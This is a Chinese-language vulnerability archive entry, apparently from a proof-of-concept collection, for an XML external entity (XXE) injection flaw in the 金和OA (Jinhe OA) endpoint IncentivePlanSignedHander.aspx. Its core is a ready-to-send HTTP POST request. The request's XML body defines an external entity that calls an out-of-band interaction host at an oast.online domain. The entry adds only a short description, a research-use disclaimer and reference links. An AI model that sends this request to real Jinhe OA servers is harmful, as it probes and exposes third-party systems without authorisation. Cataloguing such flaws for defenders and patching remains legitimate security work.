---
title: 金和OA IncentivePlanSignedHander.aspx 存在XML注入漏洞
cve: ''
severity: 高危
type: XML注入
vendor: 金和
product: 金和OA
published: '2025-10-22'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-10285.html
biupoc_url: https://poc.biu.life/ti/Foe_WmTUO-dPmF5watG_5vKNmdkbCwR3Kflx1WeK_kUaP7qqsBP_zrwkgjjAjRmGJI4UMPhM9EHJqFClHe62Mqlpykuc33fAKoFs30ZmZGVXERt72LH2CA
references:
- https://ddpoc.com/DVB-2025-10285.html
- https://www.gm7.org/archives/13772
---

# 金和OA IncentivePlanSignedHander.aspx 存在XML注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Foe_WmTUO-dPmF5watG_5vKNmdkbCwR3Kflx1WeK_kUaP7qqsBP_zrwkgjjAjRmGJI4UMPhM9EHJqFClHe62Mqlpykuc33fAKoFs30ZmZGVXERt72LH2CA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：XML注入
- **影响产品**：金和OA
- **收录日期**：2025-10-22
- **PoC 状态**：Public

## 描述

攻击者可构造恶意请求获取敏感信息。

## PoC

```http
POST /c6/JHSoft.Web.IncentivePlan/IncentivePlanSignedHander.aspx/?type=saveitemjudgement HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 158
Content-Type: application/Xml
User-Agent: Mozilla/5.0 (Windows NT 5.1) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/35.0.3319.102 Safari/537.36

<?xml version="1.0" encoding="UTF-8" ?>
<!DOCTYPE ANY [
<!ENTITY xxe SYSTEM "http://d3qqel9lt95jmc599a70ri18fy3dbxbbf.oast.online" >]>
<value>&xxe;</value>
```

独立文件：[`pocs/2025/2025_金和oa-incentiveplansignedhander-aspx-存在xml注入漏洞.http`](../../pocs/2025/2025_金和oa-incentiveplansignedhander-aspx-存在xml注入漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2025-10285.html
- https://ddpoc.com/DVB-2025-10285.html
- https://www.gm7.org/archives/13772
